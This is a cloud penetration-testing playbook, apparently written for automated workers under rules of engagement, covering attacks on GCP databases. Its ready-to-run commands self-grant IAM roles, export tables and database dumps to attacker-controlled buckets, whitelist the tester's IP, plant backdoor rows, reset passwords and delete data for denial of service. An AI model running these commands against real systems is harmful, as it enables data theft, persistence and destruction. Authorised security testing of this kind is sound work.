
# Cloud GCP Databases — BigQuery, Bigtable, Spanner, Cloud SQL, Firestore

**Operator-provisioned tools:** check `command -v gcloud`, `command -v bq`. These commands are
absent from the Exegol FULL image; if missing in the assigned pod, hand back the exact prerequisite.
Workers never install tools (core.md §5).

Scope/ROE and severity caveats: see `cloud-gcp-methodology`. File-specific:
data-store access usually means direct exposure to customer/production data —
handle any dump/export/snapshot/query result as sensitive evidence per the
engagement's rules. Visible and disruptive: public bucket/IAM-policy changes,
Cloud SQL `--assign-ip`/authorized-networks edits, Filestore NFS export-rule
changes, Pub/Sub push-endpoint redirects, any `*.delete`. Read-only first.

## Scope

- **Analytics stores** — BigQuery (dataset/table/row-policy IAM self-grants, GoogleSQL injection, export-to-GCS exfil), Bigtable (instance/table/backup/view IAM self-grants, `cbt` row abuse, Dataflow export, backup/undelete, delete-DoS), Spanner (enum + SQL execution).
- **Operational stores** — Cloud SQL (authorized-networks public exposure, password reset, user create/rotate, backup export/import exfil, brute-force/user-enum), Firestore collection export, Filestore NFS export-rule/squash abuse, Memorystore Redis/Memcached enum + RDB export.

## Analytics data stores (BigQuery, Bigtable, Spanner)

Shared pattern: **dataset/table/instance-level IAM is separate from
project-level IAM**, so a principal can hold a narrow grant on one
resource that's enough to self-escalate on it, then pivot to export/dump
the underlying data — often to a bucket the attacker controls.

### BigQuery

```bash
# Datasets & tables
bq ls                                            # datasets
bq ls <proj>:<dataset>                           # tables in dataset
bq show --format=prettyjson <proj>:<dataset>     # ACLs
bq show --format=prettyjson <proj>:<dataset>.<table>
bq show --schema <proj>:<dataset>.<table>        # column policy tags

# Data access
bq head <dataset>.<table>
bq query --nouse_legacy_sql 'SELECT * FROM `<proj>.<dataset>.<table>` LIMIT 1000'
bq extract <dataset>.<table> "gs://<bucket>/table*.csv"   # export/exfil

# IAM
bq get-iam-policy <proj>:<dataset>
bq get-iam-policy <proj>:<dataset>.<table>
bq ls --row_access_policies <proj>:<dataset>.<table>
```

Dataset access defaults to Owner for the creator + `projectOwners`, Writer
for `projectWriters`, Reader for `projectReaders`. Row-level security uses
`CREATE ROW ACCESS POLICY ... FILTER USING (...)`; column-level security
uses policy-tag taxonomies enforced via Data Catalog.

**IAM self-grant chains**:

| Permission | Abuse |
|---|---|
| `bigquery.datasets.setIamPolicy` | `bq` has no CLI verb for this — use a DCL query: `GRANT `roles/bigquery.admin` ON SCHEMA `<proj>`.<dataset> TO "user:<email>"`. |
| `bigquery.datasets.update` (+`.get`) | Read the dataset ACL (`bq show --format=prettyjson`), append your principal, write back with `bq update --source acl.json`. |
| `bigquery.tables.setIamPolicy` | `bq add-iam-policy-binding --table=true --role=roles/bigquery.admin --member=user:<email> <proj>:<dataset>.<table>`. |
| `bigquery.rowAccessPolicies.create`/`.update`/`.setIamPolicy` | `CREATE OR REPLACE ROW ACCESS POLICY` to grant yourself a filtered (or unfiltered) view of rows you otherwise couldn't see. |

**Export exfiltration**: `bq extract` (needs `bigquery.tables.export` +
`bigquery.jobs.create` + `storage.objects.create`) is the standard path
out to a bucket you control.

**SQL injection**: UNION needs `UNION ALL`; `CAST(@@project_id AS INT64)` leaks
through the error; `session_user()` names the identity; enumerate via
`INFORMATION_SCHEMA.SCHEMATA`/`.COLUMNS`.

### Whoever queries your table runs your SQL

**Assumption:** replacing a table changes only what its readers see. **Signal:** a scheduled
query, pipeline or managed service with wider data access than yours reads a dataset you can
write. **Where** (per region, needs `bigquery.jobs.listAll`), plus the service accounts of
scheduled queries (`bq ls --transfer_config --transfer_location=<LOCATION>`):

```bash
bq query --use_legacy_sql=false \
'SELECT user_email, referenced_tables, destination_table
 FROM `region-us`.INFORMATION_SCHEMA.JOBS_BY_PROJECT
 WHERE creation_time > TIMESTAMP_SUB(CURRENT_TIMESTAMP(), INTERVAL 30 DAY)'
```

A view or external table put in the table's place is evaluated with the querying identity's
rights. A view must point at data you can already read (checked when you create it), so it only
redirects the job. An external table over `gs://` is checked against the bucket at query time
alone, so it can
name an object only that identity can read, and the rows go wherever its job writes. **Test:**
map only: its tables against your `bigquery.tables.create`/`.update`/`.delete`. **Proof**
(sign-off; a disposable table the job reads and a canary object you cannot open, never a
production table): the Data Access log shows the job's identity reading the canary, and the
value appears in the output. **Not it:** an authorized view, which reads with the dataset's
grant by design; a job whose identity has no more than you. **Siblings:** a BigLake table reads
with its connection's service account, so whoever holds `bigquery.connections.delegate` on a
connection can define a table over its buckets.

### Bigtable

```bash
gcloud bigtable instances list
gcloud bigtable tables list --instances=<INSTANCE>
gcloud bigtable tables get-iam-policy <TABLE> --instance=<INSTANCE>
gcloud bigtable backups list --instance=<INSTANCE>
gcloud bigtable authorized-views list --instance=<INSTANCE> --table=<TABLE>
```

**IAM self-grant chains** — instance, table, backup, and authorized-view
IAM policies are each independently settable:

```bash
# Instance-wide admin (propagates to child clusters/tables/backups/views)
gcloud bigtable instances add-iam-policy-binding <instance> \
  --member='user:<attacker@example.com>' --role='roles/bigtable.admin'

# Table-scoped only
gcloud bigtable tables add-iam-policy-binding <table> --instance=<instance> \
  --member='user:<attacker@example.com>' --role='roles/bigtable.admin'

# Take ownership of a backup, then restore it anywhere you hold Admin/Owner
gcloud bigtable backups add-iam-policy-binding <backup> --instance=<instance> --cluster=<cluster> \
  --member='user:<attacker@example.com>' --role='roles/bigtable.admin'
```

**Data access via `cbt`** (a `gcloud` component, not in the pod: operator-provisioned, `command -v cbt`; absent: hand back):

```bash
cbt -project=<proj> -instance=<instance> read <table>
cbt -project=<proj> -instance=<instance> set <table> <row-key> <family>:<col>=<value>   # plant/backdoor rows
```

**Dump/import an entire table via Dataflow** (needs `dataflow.jobs.create`
+ `iam.serviceAccounts.actAs` on an SA that can read the source/write the
sink):

```bash
gcloud dataflow jobs run dump-bigtable \
  --gcs-location=gs://dataflow-templates-us-<REGION>/latest/Cloud_Bigtable_to_GCS_Json \
  --project=<PROJECT> --region=<REGION> \
  --parameters=bigtableProjectId=<PROJECT>,bigtableInstanceId=<INSTANCE>,bigtableTableId=<TABLE>,filenamePrefix=<PREFIX>,outputDirectory=gs://<ATTACKER_BUCKET>/raw-json/ \
  --staging-location=gs://<ATTACKER_BUCKET>/staging/
```
Swap the template for `Cloud_Bigtable_to_GCS_Parquet`/`_SequenceFile` for
other formats; `GCS_Parquet_to_Cloud_Bigtable` runs the reverse (import/
row-injection) direction.

**Recovery paths**: `bigtable.backups.restore` restores a backup into a
new table under attacker control; `bigtable.tables.undelete` recovers a
soft-deleted table within its retention window (default 7 days) —
including tables deleted by defenders during IR. Any `bigtable.*.delete`
permission (instances/clusters/tables/backups/appProfiles/authorizedViews)
is a straightforward, largely irreversible DoS primitive.

### Spanner

```bash
gcloud spanner instances list
gcloud spanner instances get-iam-policy <INSTANCE>
gcloud spanner databases list --instance <INSTANCE>
gcloud spanner databases get-iam-policy --instance <INSTANCE> <db>
gcloud spanner databases execute-sql --instance <INSTANCE> --sql <sql> <db>
gcloud spanner backups list --instance <INSTANCE>
```
Same shape as the others — enumerate instance/database/backup IAM
independently, and `execute-sql` gives direct query access once you hold
data-level permissions.

## Operational data stores (Cloud SQL, Firestore, Filestore, Memorystore)

Shared pattern: control-plane IAM (who can change the *instance*) is
distinct from the data-plane credential (who can *connect* to it) —
compromising the former is usually enough to mint or expose the latter.

### Cloud SQL

```bash
gcloud sql instances list
gcloud sql instances describe <instance>       # public/private IP, CA cert
gcloud sql databases list --instance <instance>
gcloud sql users list --instance <instance>
gcloud sql backups list --instance <instance>
```
MySQL's default `'root'@'%'` has **no password** until one is explicitly
set — a high-priority credential.

**Public exposure & connection**: no IAM permission is required to
authenticate once you can reach the port and have valid creds — the
control-plane move is exposing/whitelisting yourself:

```bash
gcloud sql instances patch $INSTANCE --authorized-networks "$(curl ifconfig.me)" --assign-ip --quiet
mysql -h <ip_db>
# or, with cloudsql.instances.get:
gcloud sql connect mysql --user=root --quiet
```
`gcloud sql instances patch --authorized-networks` **replaces** the whole
list — preserve existing entries when appending.

**User/credential abuse**:

```bash
gcloud sql users create <username> --instance <instance> --password <password>
gcloud sql users set-password <username> --instance <instance> --password <password>
```
On MySQL 8.0+, a user created without explicit database roles gets
`cloudsqlsuperuser` automatically — specify least-privilege roles during
an authorized test.

**Backup export/import/restore exfiltration**:

```bash
gcloud sql export sql <instance> gs://<bucket>/<file> --database <db>   # exfil to attacker-readable bucket
gcloud sql import sql <instance> gs://<bucket>/<file>                   # overwrite from a bucket you control
gcloud sql backups restore <backup-id> --restore-instance <instance-id> # prefer restoring into a *new* instance for stealth
```
`--no-backup` on `instances patch` disables daily backups (disruption).
`cloudsql.backupRuns.delete` removes backups outright.

**Unauthenticated**: if the SQL port is internet-reachable, standard
database brute-force tooling applies; `cloudsql.users.list` alone (via
the Admin API) enumerates valid usernames to target.

### Firestore

```bash
gcloud firestore indexes composite list
gcloud firestore export gs://<bucket>/export-<timestamp> --collection-ids='cameras','radios'
```
Collection-scoped export straight to a bucket — the main
enumeration/exfiltration primitive for this service.

This is the **GCP-native, IAM-gated** path to Firestore — `gcloud`/API
calls authorized by project or resource IAM bindings. Firestore is also
reachable through a completely different, commonly-unauthenticated surface
via the Firebase product layer (client SDK + Security Rules, no IAM
involved) — see `references/firebase-dataml.md` § Firebase (unauthenticated client-side attack surface); don't conflate the two when scoping
or reporting.

### Filestore

Managed NFS. By default every internal IP in the selected VPC can connect;
access can be restricted by IP/range with per-rule `access-mode`
(`READ_WRITE`/`READ_ONLY`) and `squash-mode` (`ROOT_SQUASH`/`NO_ROOT_SQUASH`).
May also sit behind a Private Service Access peering — enumerate VPC
peerings too, not just the primary VPC.

```bash
gcloud filestore instances list                       # get IP
gcloud filestore instances describe --zone <zone> <name>
sudo nmap -n -T5 -Pn -p 2049 --open <VPC_CIDR>         # NFS probe (also check 111/2046/2050/4045)
gcloud compute networks peerings list                  # don't miss PSA-peered subnets
```

**List and read** (the pod has no SYS_ADMIN to mount):
`showmount` and `nxc` are present in the Exegol FULL image. Check them in the
assigned pod before use; if missing, hand back the exact prerequisite.
**Operator-only recipe — workers do not run:** `apt-get install nfs-common`
on an appropriate operator-managed image before the run (core.md §5).

```bash
# Check command -v showmount and command -v nxc; if missing, hand back, never install.
showmount -e <FILESTORE_IP>
nxc nfs <FILESTORE_IP> --share /<SHARE_NAME> --ls /
nxc nfs <FILESTORE_IP> --share /<SHARE_NAME> --get-file /path/file ./file
```

**Widen access via export-rule edit** (needs instance-update permission):
```bash
gcloud filestore instances update <instance> --zone=<zone> --flags-file=nfs.json
# nfs.json sets access-mode=READ_WRITE, ip-ranges=[<your-ip>/32], squash-mode=NO_ROOT_SQUASH
```
`NO_ROOT_SQUASH` grants root on the export; gcloud rejects `anon_uid`/
`anon_gid` when `NO_ROOT_SQUASH` is set — use `ROOT_SQUASH` if anonymous
UID mapping is needed instead.

**Backup-based access** (when you can't touch the live share):
```bash
gcloud filestore backups create <name> --region=<region> --instance=<instance> --instance-zone=<zone> --file-share=<share>
gcloud filestore instances restore <new-instance> --zone=<zone> --file-share=<share> --source-backup=<name> --source-backup-region=<region>
```
There's no direct GCP-privilege-escalation path through Filestore itself
— its value is data exposure and credential/config discovery inside the
mounted share.

### Memorystore

```bash
gcloud redis instances list --region <REGION>
gcloud redis instances describe <INSTANCE> --region <REGION>          # AuthTokenEnabled?
gcloud redis instances export gs://<bucket>/<instance>.rdb <INSTANCE> --region <REGION>

gcloud memcache instances list --region <REGION>   # Memcached, now deprecated by Google
```
Check whether Redis `AUTH` is enabled before assuming unauthenticated
access — if disabled and the VPC-scoped network path is reachable,
standard unauthenticated-Redis technique classes (`CONFIG SET`, Lua
`EVAL`, module-load RCE) apply directly. `redis instances export` writes
a full RDB snapshot to any bucket you can reach.

## Next steps

- Sibling surfaces → `references/firebase-dataml.md`, `references/storage-data.md`
- Broader cross-service chaining: see `references/storage-data.md`'s Next steps.
